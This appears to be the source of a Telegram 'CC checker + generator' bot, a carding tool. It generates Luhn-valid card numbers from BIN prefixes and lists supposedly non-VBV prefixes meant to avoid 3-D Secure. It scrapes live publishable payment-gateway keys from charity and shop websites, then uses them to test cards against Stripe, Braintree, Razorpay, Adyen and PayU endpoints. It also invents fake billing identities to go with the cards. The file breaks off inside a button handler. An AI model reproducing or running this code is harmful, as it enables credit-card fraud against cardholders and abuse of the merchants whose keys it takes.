# cc_checker_bot.py — v2 (bulk + multi-gateway + fake address)
import re
import os
import random
import asyncio
import aiohttp
from io import BytesIO
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    MessageHandler,
    CallbackQueryHandler,
    ContextTypes,
    filters,
)

BOT_TOKEN = os.environ["BOT_TOKEN"]

NON_VBV_PREFIXES = [
    "400115", "400563", "400906", "401053", "401178", "402361",
    "403764", "404588", "405412", "406123", "407158", "408234",
    "409312", "410001", "411090", "412167", "413245", "414322",
    "415401", "416478", "417556", "418634", "419712", "420789",
    "421867", "422945", "424023", "425101", "426178", "427256",
    "428334", "429412", "430489", "431567", "432645", "433723",
    "434801", "435878", "436956", "438034", "439112", "440189",
    "441267", "442345", "443423", "444501", "445578", "446656",
    "447734", "448812", "449889", "450967", "452045", "453123",
    "454201", "455278", "456356", "457434", "458512", "459589",
    "460667", "461745", "462823", "463901", "464978", "466056",
    "467134", "468212", "469289", "470367", "471445", "472523",
    "473601", "474678", "475756", "476834", "477912", "478989",
    "480067", "481145", "482223", "483301", "484378", "485456",
    "486534", "487612", "488689", "489767", "490845", "491923",
    "493001", "494078", "495156", "496234", "497312", "498389",
    "499467", "400229", "401147", "402065", "403983", "404901",
    "405819", "406737", "407655", "408573", "409491", "410409",
    "411327", "412245", "413163", "414081", "415999", "416917",
    "417835", "418753", "419671", "420589", "421507", "422425",
    "423343", "424261", "425179", "426097", "427015", "428933",
    "429851", "430769", "431687", "432605", "433523", "434441",
    "435359", "436277", "437195", "438113", "439031", "440949",
    "441867", "442785", "443703", "444621", "445539", "446457",
    "447375", "448293", "449211", "450129", "451047", "452965",
    "453883", "454801", "455719", "456637", "457555", "458473",
    "459391", "460309", "461227", "462145", "463063", "463981",
    "464899", "465817", "466735", "467653", "468571", "469489",
]

# ─── Scrape Targets ───────────────────────────────────────────────
SCRAPE_TARGETS_DEFAULT = [
    "https://www.savethemanatee.org/donate/",
    "https://donate.wikimedia.org/",
    "https://www.khanacademy.org/donate",
    "https://www.doctorswithoutborders.org/donate",
    "https://www.aclu.org/donate",
    "https://www.eff.org/donate",
    "https://www.npr.org/",
    "https://www.propublica.org/donate",
    "https://www.patreon.com/",
    "https://www.medium.com/",
]

SCRAPE_TARGETS_EXTRA = [
    "https://www.plannedparenthood.org/donate",
    "https://www.theatlantic.com/",
    "https://www.change.org/",
    "https://www.gofundme.com/",
    "https://www.kickstarter.com/",
    "https://www.indiegogo.com/",
    "https://store.steampowered.com/",
    "https://www.digitalocean.com/",
    "https://www.namecheap.com/",
    "https://www.squarespace.com/",
    "https://www.shopify.com/",
    "https://www.bigcartel.com/",
    "https://www.memberful.com/",
    "https://www.podia.com/",
    "https://www.teachable.com/",
]

# key patterns per gateway — used in scrape_one_all()
GATEWAY_KEY_PATTERNS: dict[str, list[str]] = {
    "stripe":    [
        r'pk_live_[a-zA-Z0-9]{20,110}',
        r'publishableKey["\s:=]+["\']?(pk_live_[a-zA-Z0-9]{20,110})',
        r'stripeKey["\s:=]+["\']?(pk_live_[a-zA-Z0-9]{20,110})',
        r'NEXT_PUBLIC_STRIPE[_A-Z]*["\s:=]+["\']?(pk_live_[a-zA-Z0-9]{20,110})',
    ],
    "braintree": [
        r'[a-z]+_production_[a-zA-Z0-9]{8,60}_[a-zA-Z0-9]{8,60}',
        r'tokenizationKey["\s:=]+["\']?([a-z]+_production_[a-zA-Z0-9]{8,60}_[a-zA-Z0-9]{8,60})',
        r'braintreeKey["\s:=]+["\']?([a-z]+_production_[a-zA-Z0-9]{8,60}_[a-zA-Z0-9]{8,60})',
    ],
    "razorpay":  [
        r'rzp_live_[a-zA-Z0-9]{14,30}',
        r'key_id["\s:=]+["\']?(rzp_live_[a-zA-Z0-9]{14,30})',
        r'RAZORPAY[_A-Z]*KEY["\s:=]+["\']?(rzp_live_[a-zA-Z0-9]{14,30})',
    ],
    "adyen":     [
        r'live_[a-zA-Z0-9]{80,120}',
        r'clientKey["\s:=]+["\']?(live_[a-zA-Z0-9]{80,120})',
        r'ADYEN[_A-Z]*KEY["\s:=]+["\']?(live_[a-zA-Z0-9]{80,120})',
    ],
    "payu":      [
        r'merchant_key["\s:=]+["\']?([a-zA-Z0-9]{5,12})',
        r'payuKey["\s:=]+["\']?([a-zA-Z0-9]{5,12})',
        r'PAYU[_A-Z]*KEY["\s:=]+["\']?([a-zA-Z0-9]{5,12})',
    ],
}

# shared key cache — { "stripe": "pk_live_...", "braintree": "...", ... }
cached_keys: dict[str, str] = {}

user_state: dict[int, str] = {}

# ─── Fake Address Generator ───────────────────────────────────────
# Full country-aware address data
_ADDR_DB: dict[str, dict] = {
    "US": {
        "first": ["James","John","Robert","Michael","William","David","Richard",
                  "Mary","Patricia","Jennifer","Linda","Barbara","Susan","Jessica"],
        "last":  ["Smith","Johnson","Williams","Brown","Jones","Garcia","Miller",
                  "Davis","Wilson","Martinez","Anderson","Taylor","Thomas","Jackson"],
        "state_city": {
            "CA": (["Los Angeles","San Francisco","San Diego","Sacramento","Fresno"], "9"),
            "TX": (["Houston","Dallas","Austin","San Antonio","Fort Worth"],       "7"),
            "NY": (["New York City","Buffalo","Albany","Rochester","Yonkers"],     "1"),
            "FL": (["Miami","Orlando","Tampa","Jacksonville","St. Petersburg"],    "3"),
            "IL": (["Chicago","Aurora","Naperville","Rockford","Joliet"],          "6"),
            "WA": (["Seattle","Spokane","Tacoma","Bellevue","Everett"],            "98"),
            "OH": (["Columbus","Cleveland","Cincinnati","Toledo","Akron"],         "4"),
            "GA": (["Atlanta","Augusta","Columbus","Savannah","Macon"],            "3"),
            "NC": (["Charlotte","Raleigh","Greensboro","Durham","Winston-Salem"],  "2"),
            "MI": (["Detroit","Grand Rapids","Warren","Sterling Heights","Flint"], "4"),
        },
        "streets": ["Main St","Oak Ave","Maple Dr","Cedar Ln","Elm St",
                    "Park Blvd","Lake Rd","Hill Dr","River Rd","Forest Ave"],
        "phone":   "+1-{a}{b}{c}-{d}{e}{f}-{g}{h}{i}{j}",
        "zip_fn":  lambda prefix: f"{prefix}{random.randint(10000, 99999)}"[:5],
    },
    "IN": {
        "first": ["Rahul","Priya","Amit","Sneha","Raj","Pooja","Vikram","Ananya",
                  "Suresh","Deepa","Arjun","Kavya","Nikhil","Shreya","Rohit"],
        "last":  ["Sharma","Patel","Singh","Kumar","Gupta","Shah","Verma",
                  "Joshi","Nair","Reddy","Mehta","Iyer","Pillai","Yadav"],
        "state_city": {
            "MH": (["Mumbai","Pune","Nagpur","Nashik","Aurangabad"],      "4"),
            "DL": (["New Delhi","Dwarka","Rohini","Vasant Kunj","Noida"], "11"),
            "KA": (["Bangalore","Mysore","Mangalore","Hubli","Belgaum"],  "56"),
            "TN": (["Chennai","Coimbatore","Madurai","Salem","Trichy"],   "6"),
            "UP": (["Lucknow","Kanpur","Agra","Varanasi","Meerut"],       "2"),
            "GJ": (["Ahmedabad","Surat","Vadodara","Rajkot","Bhavnagar"], "38"),
            "RJ": (["Jaipur","Jodhpur","Udaipur","Kota","Ajmer"],         "30"),
            "WB": (["Kolkata","Howrah","Durgapur","Asansol","Siliguri"],  "7"),
            "AP": (["Visakhapatnam","Vijayawada","Guntur","Nellore"],     "5"),
            "TS": (["Hyderabad","Warangal","Nizamabad","Karimnagar"],     "5"),
        },
        "streets": ["MG Road","Gandhi Nagar","Nehru Street","Patel Colony",
                    "Civil Lines","Sector 14","Railway Colony","New Colony","Station Road"],
        "phone":   "+91-{a}{b}{b}{c}{d}-{e}{f}{g}{h}{i}",
        "zip_fn":  lambda prefix: f"{prefix}{random.randint(10000,99999)}"[:6],
    },
    "GB": {
        "first": ["Oliver","Jack","Harry","George","Noah","Olivia","Emma","Isla","Ava","Mia"],
        "last":  ["Smith","Jones","Williams","Taylor","Brown","Davies","Evans","Wilson","Thomas"],
        "state_city": {
            "ENG": (["London","Manchester","Birmingham","Leeds","Bristol"], "EC"),
            "SCT": (["Edinburgh","Glasgow","Aberdeen","Dundee"],           "EH"),
            "WLS": (["Cardiff","Swansea","Newport","Wrexham"],             "CF"),
        },
        "streets": ["High Street","Church Lane","Victoria Road","King Street",
                    "Queen Street","Station Road","London Road","Park Avenue"],
        "phone":   "+44-7{a}{b}{c}-{d}{e}{f}-{g}{h}{i}",
        "zip_fn":  lambda prefix: (
            f"{prefix}{random.randint(1,9)} "
            f"{random.randint(1,9)}"
            f"{random.choice('ABCDEFGHJKLMNPQRSTUVWXYZ')}"
            f"{random.choice('ABCDEFGHJKLMNPQRSTUVWXYZ')}"
        ),
    },
    "CA": {
        "first": ["Liam","Emma","Noah","Olivia","William","Ava","James","Isabella","Logan","Charlotte"],
        "last":  ["Smith","Brown","Tremblay","Martin","Roy","Wilson","MacDonald","Taylor","Anderson"],
        "state_city": {
            "ON": (["Toronto","Ottawa","Hamilton","London","Windsor"],    "M"),
            "BC": (["Vancouver","Victoria","Kelowna","Abbotsford"],      "V"),
            "QC": (["Montreal","Quebec City","Laval","Gatineau"],        "H"),
            "AB": (["Calgary","Edmonton","Red Deer","Lethbridge"],       "T"),
            "MB": (["Winnipeg","Brandon","Steinbach"],                   "R"),
        },
        "streets": ["Maple Ave","Oak Street","Queen Street","King Street",
                    "Main Street","Yonge Street","Bayview Ave","Dundas Street"],
        "phone":   "+1-{a}{b}{c}-{d}{e}{f}-{g}{h}{i}{j}",
        "zip_fn":  lambda prefix: (
            f"{prefix}{random.randint(0,9)}{random.choice('ABCDEFGHIJKLMNOPQRSTUVWXYZ')} "
            f"{random.randint(0,9)}{random.choice('ABCDEFGHIJKLMNOPQRSTUVWXYZ')}{random.randint(0,9)}"
        ),
    },
    "AU": {
        "first": ["Oliver","William","Jack","Noah","Thomas","Charlotte","Olivia","Ava","Isla","Mia"],
        "last":  ["Smith","Jones","Williams","Brown","Wilson","Taylor","Johnson","White","Martin"],
        "state_city": {
            "NSW": (["Sydney","Newcastle","Wollongong","Parramatta"],     "2"),
            "VIC": (["Melbourne","Geelong","Ballarat","Bendigo"],         "3"),
            "QLD": (["Brisbane","Gold Coast","Sunshine Coast","Cairns"],  "4"),
            "WA":  (["Perth","Fremantle","Mandurah","Rockingham"],        "6"),
            "SA":  (["Adelaide","Glenelg","Mount Gambier","Whyalla"],     "5"),
        },
        "streets": ["Beach Road","High Street","Main Street","Victoria Street",
                    "King Street","Pacific Hwy","Princes Hwy","Great Ocean Rd"],
        "phone":   "+61-4{a}{b}-{c}{d}{e}-{f}{g}{h}",
        "zip_fn":  lambda prefix: f"{prefix}{random.randint(100,999)}",
    },
    "DE": {
        "first": ["Luca","Leon","Paul","Jonas","Felix","Emma","Hannah","Mia","Lena","Laura"],
        "last":  ["Müller","Schmidt","Schneider","Fischer","Weber","Meyer","Wagner","Becker"],
        "state_city": {
            "BY": (["Munich","Nuremberg","Augsburg","Regensburg"],   "8"),
            "BE": (["Berlin","Charlottenburg","Spandau","Pankow"],   "1"),
            "HH": (["Hamburg","Altona","Wandsbek","Bergedorf"],      "2"),
            "NW": (["Cologne","Düsseldorf","Dortmund","Essen"],      "4"),
        },
        "streets": ["Hauptstraße","Bahnhofstraße","Schillerstraße","Goethestraße",
                    "Kirchstraße","Berliner Straße","Gartenstraße"],
        "phone":   "+49-{a}{b}{c}-{d}{e}{f}{g}{h}",
        "zip_fn":  lambda prefix: f"{prefix}{random.randint(1000,9999)}",
    },
}

_DEFAULT_ADDR = {
    "first": ["Alex","Jordan","Morgan","Taylor","Casey"],
    "last":  ["Smith","Johnson","Williams","Brown","Jones"],
    "state_city": {"XX": (["Unknown City"], "00")},
    "streets": ["Main Street","Central Ave"],
    "phone": "+1-555-{a}{b}{c}-{d}{e}{f}{g}",
    "zip_fn": lambda prefix: f"{random.randint(10000,99999)}",
}

def _rand_digits(n: int) -> str:
    return "".join(str(random.randint(0, 9)) for _ in range(n))

def fake_address(country_code: str) -> dict:
    db    = _ADDR_DB.get(country_code.upper(), _DEFAULT_ADDR)
    state = random.choice(list(db["state_city"].keys()))
    cities, zip_prefix = db["state_city"][state]
    city  = random.choice(cities)
    house = random.randint(1, 999)
    street = random.choice(db["streets"])
    # fill placeholders like {a}{b} with random digits
    phone_tpl = db["phone"]
    phone = re.sub(r'\{[a-z]\}', lambda _: str(random.randint(0, 9)), phone_tpl)
    name  = f"{random.choice(db['first'])} {random.choice(db['last'])}"
    zipcode = db["zip_fn"](zip_prefix)
    return {
        "name":    name,
        "address": f"{house} {street}",
        "city":    city,
        "state":   state,
        "zip":     zipcode,
        "country": country_code.upper(),
        "phone":   phone,
    }

# ─── Luhn ─────────────────────────────────────────────────────────
def luhn_check(card_number: str) -> bool:
    digits = [int(d) for d in card_number if d.isdigit()]
    if not (13 <= len(digits) <= 19):
        return False
    total = 0
    for i, d in enumerate(digits[::-1]):
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10 == 0

def luhn_complete(partial: str) -> str:
    digits = [int(d) for d in partial] + [0]
    total  = 0
    for i, d in enumerate(digits[::-1]):
        if i == 0:
            continue
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    digits[-1] = (10 - (total % 10)) % 10
    return "".join(str(d) for d in digits)

# ─── Generator ────────────────────────────────────────────────────
def generate_cc(bin_prefix: str, length: int = 16) -> str:
    pad    = length - 1 - len(bin_prefix)
    middle = "".join(str(random.randint(0, 9)) for _ in range(max(pad, 0)))
    return luhn_complete(bin_prefix + middle)

def random_expiry():
    return str(random.randint(1, 12)).zfill(2), str(random.randint(26, 30))

def random_cvv(amex: bool = False) -> str:
    return "".join(str(random.randint(0, 9)) for _ in range(4 if amex else 3))

def generate_batch(bin_prefix: str, count: int = 1000) -> list[dict]:
    is_amex = bin_prefix.startswith("3")
    cards, seen, attempts = [], set(), 0
    while len(cards) < count and attempts < count * 5:
        attempts += 1
        cc = generate_cc(bin_prefix)
        if cc in seen:
            continue
        seen.add(cc)
        m, y = random_expiry()
        cards.append({"card": cc, "month": m, "year": y, "cvv": random_cvv(is_amex)})
    return cards

# ─── VBV ──────────────────────────────────────────────────────────
def check_vbv(card: str, bin_data: dict) -> str:
    if card[:6] in NON_VBV_PREFIXES:
        return "non_vbv"
    if bin_data.get("prepaid"):
        return "non_vbv"
    if bin_data.get("type", "").lower() == "debit" and bin_data.get("scheme", "").lower() in ["visa", "mastercard"]:
        return "likely_non_vbv"
    if any(x in bin_data.get("brand", "").lower() for x in ["corporate", "business", "purchasing"]):
        return "non_vbv"
    return "vbv"

def vbv_label(status: str) -> str:
    return {
        "non_vbv":        "🟢 Non-VBV",
        "likely_non_vbv": "🟡 Likely Non-VBV",
        "vbv":            "🔴 VBV",
    }.get(status, "🔴 VBV")

# ─── BIN Lookup ───────────────────────────────────────────────────
async def bin_lookup(bin_number: str) -> dict:
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(
                f"https://lookup.binlist.net/{bin_number[:8]}",
                headers={"Accept-Version": "3"},
                timeout=aiohttp.ClientTimeout(total=5),
            ) as r:
                if r.status == 200:
                    return await r.json()
    except Exception:
        pass
    return {}

# ─── Brand ────────────────────────────────────────────────────────
def detect_brand(number: str) -> str:
    n = number.replace(" ", "").replace("-", "")
    for brand, pattern in {
        "Visa":        r"^4[0-9]{12}(?:[0-9]{3})?$",
        "Mastercard":  r"^5[1-5][0-9]{14}$|^2(2[2-9][1-9]|[3-6][0-9]{2}|7[01][0-9]|720)[0-9]{12}$",
        "Amex":        r"^3[47][0-9]{13}$",
        "Discover":    r"^6(?:011|5[0-9]{2})[0-9]{12}$",
        "JCB":         r"^(?:2131|1800|35\d{3})\d{11}$",
        "Diners Club": r"^3(?:0[0-5]|[68][0-9])[0-9]{11}$",
        "UnionPay":    r"^(62[0-9]{14,17})$",
        "Maestro":     r"^(?:5018|5020|5038|6304|6759|6761|6763)[0-9]{8,15}$",
        "Mir":         r"^220[0-4][0-9]{12}$",
    }.items():
        if re.match(pattern, n):
            return brand
    return "Unknown"

# ─── Multi-Gateway Scraper ────────────────────────────────────────
async def scrape_one_all(session: aiohttp.ClientSession, url: str) -> dict[str, str]:
    """Scrape a URL for all known gateway key types. Returns {gateway: key}."""
    found: dict[str, str] = {}
    try:
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36",
            "Accept":     "text/html,application/xhtml+xml,*/*;q=0.8",
        }
        async with session.get(url, headers=headers, timeout=aiohttp.ClientTimeout(total=8)) as r:
            if r.status != 200:
                return found
            text = await r.text()
            for gw, patterns in GATEWAY_KEY_PATTERNS.items():
                if gw in found:
                    continue
                for pat in patterns:
                    m = re.search(pat, text)
                    if m:
                        key = (m.group(1) if m.lastindex else m.group(0)).strip("\"' ")
                        # basic sanity — right prefix
                        prefixes = {
                            "stripe":    "pk_live_",
                            "braintree": "_production_",
                            "razorpay":  "rzp_live_",
                            "adyen":     "live_",
                            "payu":      "",   # no fixed prefix
                        }
                        if prefixes[gw] in key or prefixes[gw] == "":
                            found[gw] = key
                            break
    except Exception:
        pass
    return found

async def scrape_all_gateways(targets: list[str], progress_msg=None) -> dict:
    """
    Returns {
        "keys":     {"stripe": key, "braintree": key, ...},
        "tried":    N,
        "found_at": {gw: url},
    }
    """
    keys:     dict[str, str] = {}
    found_at: dict[str, str] = {}
    tried = 0

    async with aiohttp.ClientSession() as session:
        for url in targets:
            tried += 1
            remaining = {k for k in GATEWAY_KEY_PATTERNS if k not in keys}
            if not remaining:
                break
            if progress_msg:
                try:
                    await progress_msg.edit_text(
                        f"🔑 *Gateway keys dhundh raha hun...*\n\n"
                        f"Sites tried: `{tried}/{len(targets)}`\n"
                        f"Current: `{url[:45]}`\n"
                        f"Found: `{', '.join(keys.keys()) or 'none'}`",
                        parse_mode="Markdown",
                    )
                except Exception:
                    pass
            batch = await scrape_one_all(session, url)
            for gw, key in batch.items():
                if gw not in keys:
                    keys[gw]     = key
                    found_at[gw] = url

    # merge into cached_keys
    for gw, key in keys.items():
        cached_keys[gw] = key

    return {"keys": keys, "tried": tried, "found_at": found_at}

# ─── Gateway Check Functions ──────────────────────────────────────
# Each returns {"status": "live"|"dead"|"unknown"|"no_key", "msg": str}

STRIPE_LIVE_CODES = {
    "card_declined","insufficient_funds","do_not_honor",
    "transaction_not_allowed","card_not_supported",
    "currency_not_supported","duplicate_transaction",
}
STRIPE_DEAD_CODES = {
    "incorrect_number","invalid_number","invalid_expiry_month",
    "invalid_expiry_year","invalid_cvc","expired_card",
    "lost_card","stolen_card",
}

async def gw_stripe(session: aiohttp.ClientSession, card: dict) -> dict:
    key = cached_keys.get("stripe")
    if not key:
        return {"status": "no_key", "msg": "No Key"}
    data = {
        "type":                  "card",
        "card[number]":          card["card"],
        "card[exp_month]":       card["month"],
        "card[exp_year]":        "20" + card["year"],
        "card[cvc]":             card["cvv"],
        "billing_details[name]": "John Doe",
    }
    headers = {
        "Authorization": f"Bearer {key}",
        "Content-Type":  "application/x-www-form-urlencoded",
        "User-Agent":    "Mozilla/5.0",
    }
    try:
        async with session.post(
            "https://api.stripe.com/v1/payment_methods",
            data=data, headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            resp = await r.json()
            if r.status == 200 and resp.get("id"):
                return {"status": "live", "msg": "Tokenized ✅"}
            err  = resp.get("error", {})
            code = err.get("code", "")
            msg  = err.get("message", "unknown")[:50]
            if code in STRIPE_LIVE_CODES:
                return {"status": "live",    "msg": msg}
            elif code in STRIPE_DEAD_CODES:
                return {"status": "dead",    "msg": msg}
            return {"status": "unknown", "msg": msg}
    except asyncio.TimeoutError:
        return {"status": "unknown", "msg": "Timeout"}
    except Exception as e:
        return {"status": "unknown", "msg": str(e)[:40]}

async def gw_braintree(session: aiohttp.ClientSession, card: dict) -> dict:
    key = cached_keys.get("braintree")
    if not key:
        return {"status": "no_key", "msg": "No Key"}
    gql_query = """
    mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
      tokenizeCreditCard(input: $input) {
        paymentMethod {
          id
          details {
            ... on CreditCardDetails { last4 expirationMonth expirationYear }
          }
        }
      }
    }
    """
    variables = {
        "input": {
            "creditCard": {
                "number":          card["card"],
                "expirationMonth": card["month"],
                "expirationYear":  "20" + card["year"],
                "cvv":             card["cvv"],
            }
        }
    }
    headers = {
        "Authorization":  f"Bearer {key}",
        "Braintree-Version": "2018-05-10",
        "Content-Type":   "application/json",
    }
    try:
        async with session.post(
            "https://payments.braintree-api.com/graphql",
            json={"query": gql_query, "variables": variables},
            headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            resp = await r.json()
            if "errors" in resp:
                err_msg = resp["errors"][0].get("message", "unknown").lower()
                if any(x in err_msg for x in ["invalid", "expired", "luhn", "number"]):
                    return {"status": "dead",    "msg": resp["errors"][0].get("message","")[:50]}
                return {"status": "unknown", "msg": resp["errors"][0].get("message","")[:50]}
            pm = (resp.get("data") or {}).get("tokenizeCreditCard", {}).get("paymentMethod")
            if pm:
                return {"status": "live", "msg": f"Tokenized ✅ last4={pm.get('details',{}).get('last4','')}"}
            return {"status": "unknown", "msg": "No data"}
    except asyncio.TimeoutError:
        return {"status": "unknown", "msg": "Timeout"}
    except Exception as e:
        return {"status": "unknown", "msg": str(e)[:40]}

async def gw_razorpay(session: aiohttp.ClientSession, card: dict) -> dict:
    key = cached_keys.get("razorpay")
    if not key:
        return {"status": "no_key", "msg": "No Key"}
    # Razorpay checkout card validation endpoint (uses key_id as basic-auth user)
    # Creates a minimal order-less card tokenization ping
    headers = {
        "Content-Type": "application/json",
        "User-Agent":   "Mozilla/5.0",
    }
    data = {
        "entity": "token",
        "card": {
            "number":           card["card"],
            "expiry_month":     card["month"],
            "expiry_year":      "20" + card["year"],
            "cvv":              card["cvv"],
            "name":             "Test User",
        }
    }
    try:
        async with session.post(
            "https://api.razorpay.com/v1/tokens",
            json=data,
            auth=aiohttp.BasicAuth(key, ""),
            headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            resp = await r.json()
            if r.status in (200, 201) and resp.get("id"):
                return {"status": "live",    "msg": "Token Created ✅"}
            err   = resp.get("error", {})
            code  = err.get("code", "")
            descr = err.get("description", err.get("field", "unknown"))[:50]
            if any(x in str(code).lower() for x in ["invalid", "expired", "bad_request"]):
                return {"status": "dead",    "msg": descr}
            if r.status == 401:
                return {"status": "unknown", "msg": "Auth Failed (need secret)"}
            return {"status": "unknown", "msg": descr}
    except asyncio.TimeoutError:
        return {"status": "unknown", "msg": "Timeout"}
    except Exception as e:
        return {"status": "unknown", "msg": str(e)[:40]}

async def gw_adyen(session: aiohttp.ClientSession, card: dict) -> dict:
    key = cached_keys.get("adyen")
    if not key:
        return {"status": "no_key", "msg": "No Key"}
    # Adyen client-side encryption / tokenization ping via their Web Components token endpoint
    headers = {
        "X-API-Key":    key,
        "Content-Type": "application/json",
    }
    data = {
        "type":        "scheme",
        "number":      card["card"],
        "expiryMonth": card["month"],
        "expiryYear":  "20" + card["year"],
        "cvc":         card["cvv"],
        "holderName":  "Test User",
    }
    try:
        async with session.post(
            "https://checkoutshopper-live.adyen.com/checkoutshopper/v3/generateToken",
            json=data,
            headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            resp = await r.json()
            if r.status == 200 and resp.get("token"):
                return {"status": "live",    "msg": "Token Generated ✅"}
            status = resp.get("status", r.status)
            msg    = resp.get("message", resp.get("errorCode", "unknown"))[:50]
            if any(x in str(msg).lower() for x in ["invalid", "expired", "luhn", "number"]):
                return {"status": "dead",    "msg": msg}
            return {"status": "unknown", "msg": msg}
    except asyncio.TimeoutError:
        return {"status": "unknown", "msg": "Timeout"}
    except Exception as e:
        return {"status": "unknown", "msg": str(e)[:40]}

async def gw_payu(session: aiohttp.ClientSession, card: dict) -> dict:
    key = cached_keys.get("payu")
    if not key:
        return {"status": "no_key", "msg": "No Key"}
    # PayU India — card bin check endpoint (public, needs merchant key for auth)
    # We can hit their bin API with just merchant key
    try:
        async with session.get(
            f"https://info.payu.in/merchant/postservice.php?form=2",
            params={
                "key":    key,
                "command":"get_bin_info",
                "var1":   card["card"][:6],
                "hash":   "0" * 64,  # will get rejected but tells us key validity
            },
            timeout=aiohttp.ClientTimeout(total=8),
        ) as r:
            text = await r.text()
            if "Invalid" in text or "invalid" in text:
                return {"status": "dead",    "msg": "Invalid (key/card)"}
            if "error" in text.lower():
                return {"status": "unknown", "msg": text[:50]}
            return {"status": "live",    "msg": "Reachable ✅"}
    except asyncio.TimeoutError:
        return {"status": "unknown", "msg": "Timeout"}
    except Exception as e:
        return {"status": "unknown", "msg": str(e)[:40]}

# gateway registry — name, function, label
GATEWAYS: list[tuple[str, str]] = [
    ("stripe",    "Stripe"),
    ("braintree", "Braintree"),
    ("razorpay",  "Razorpay"),
    ("adyen",     "Adyen"),
    ("payu",      "PayU"),
]

GW_FUNCS = {
    "stripe":    gw_stripe,
    "braintree": gw_braintree,
    "razorpay":  gw_razorpay,
    "adyen":     gw_adyen,
    "payu":      gw_payu,
}

GW_STATUS_ICON = {
    "live":    "✅",
    "dead":    "❌",
    "unknown": "⚠️",
    "no_key":  "🔑",
}

async def run_gateway_checks(card: dict) -> str:
    """Run all gateways concurrently and return a formatted multi-line string."""
    async with aiohttp.ClientSession() as session:
        tasks   = {gw_id: GW_FUNCS[gw_id](session, card) for gw_id, _ in GATEWAYS}
        results = await asyncio.gather(*tasks.values(), return_exceptions=True)

    lines = ["**🌐 Gateway Results:**"]
    for (gw_id, gw_label), result in zip(GATEWAYS, results):
        if isinstance(result, Exception):
            icon, msg = "⚠️", "Error"
        else:
            icon = GW_STATUS_ICON.get(result["status"], "⚠️")
            msg  = result["msg"]
        lines.append(f"`{gw_label:<12}` {icon} `{msg}`")
    return "\n".join(lines)

# ─── CC Parsing ───────────────────────────────────────────────────
def parse_cc_input(text: str) -> dict | None:
    """Parse a single CC line. Returns None if invalid."""
    parts   = re.split(r"[|\s/]+", text.strip())
    cleaned = re.sub(r"[\s\-]", "", parts[0]) if parts else ""
    if not cleaned.isdigit() or not (13 <= len(cleaned) <= 19):
        return None
    return {
        "card":  cleaned,
        "month": parts[1] if len(parts) > 1 else "??",
        "year":  parts[2] if len(parts) > 2 else "??",
        "cvv":   parts[3] if len(parts) > 3 else "???",
    }

def parse_bulk_cc_input(text: str) -> list[dict]:
    """Parse multiple CC lines from a block of text. Returns list of parsed cards."""
    cards = []
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parsed = parse_cc_input(line)
        if parsed:
            cards.append(parsed)
    return cards

# ─── Result Builder ───────────────────────────────────────────────
def build_result(parsed: dict, luhn: bool, bin_data: dict,
                 gateway_text: str = "", addr: dict | None = None) -> str:
    card  = parsed["card"]
    b     = bin_data
    country_code = b.get("country", {}).get("alpha2", "US")

    if addr is None:
        addr = fake_address(country_code)

    lines = [
        f"💳 `{card[:6]}{'x'*(len(card)-10)}{card[-4:]}`\n",
        f"**Luhn:** {'✅ Valid' if luhn else '❌ Invalid'}",
        f"**3DS/VBV:** {vbv_label(check_vbv(card, b))}",
        f"**Brand:** {b.get('brand', detect_brand(card))}",
        f"**Scheme:** {b.get('scheme', '?').upper()}",
        f"**Type:** {b.get('type', '?').capitalize()}",
        f"**Prepaid:** {'Yes' if b.get('prepaid') else 'No'}\n",
        f"**Expiry:** {parsed['month']}/{parsed['year']} | **CVV:** {parsed['cvv']}\n",
        f"**Bank:** {b.get('bank', {}).get('name', '?')}",
        f"**Country:** {b.get('country', {}).get('emoji', '')} "
            f"{b.get('country', {}).get('name', '?')} "
            f"({b.get('country', {}).get('currency', '?')})\n",
        "**📍 Fake Address:**",
        f"`Name:    {addr['name']}`",
        f"`Address: {addr['address']}`",
        f"`City:    {addr['city']}, {addr['state']}`",
        f"`ZIP:     {addr['zip']}`",
        f"`Country: {addr['country']}`",
        f"`Phone:   {addr['phone']}`",
    ]

    if gateway_text:
        lines.append("")
        lines.append(gateway_text)

    return "\n".join(lines)

# ─── Keyboards ────────────────────────────────────────────────────
def main_menu() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("🔍 Check CC",     callback_data="menu_chk"),
            InlineKeyboardButton("📋 Bulk Check",   callback_data="menu_bulk"),
        ],
        [
            InlineKeyboardButton("⚙️ Generate BIN", callback_data="menu_gen"),
            InlineKeyboardButton("🤖 Auto Mode",    callback_data="menu_auto"),
        ],
        [
            InlineKeyboardButton("🔄 More Scrape",  callback_data="menu_scrape"),
            InlineKeyboardButton("ℹ️ Help",          callback_data="menu_help"),
        ],
    ])

def back_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="menu_main")]])

# ─── /start ───────────────────────────────────────────────────────
async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    user_state.pop(update.effective_user.id, None)
    text = "👾 *CC Checker + Generator Bot v2*\n━━━━━━━━━━━━━━━━━━━━━\nNeeche se option choose karo 👇"
    if update.message:
        await update.message.reply_text(text, parse_mode="Markdown", reply_markup=main_menu())
    else:
        await update.callback_query.edit_message_text(text, parse_mode="Markdown", reply_markup=main_menu())

# ─── Buttons ──────────────────────────────────────────────────────
async def button_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()

    if q.data == "menu_main":
        user_state.pop(uid, None)
        await q.edit_message_text(
            "👾 *CC Checker + Generator Bot v2*\n━━━━━━━━━━━━━━━━━━━━━\nNeeche se option choose karo 👇",
            parse_mode="Markdown", reply_markup=main_menu(),
        )

    elif q.data == "menu_chk":
        user_state[uid] = "awaiting_chk"
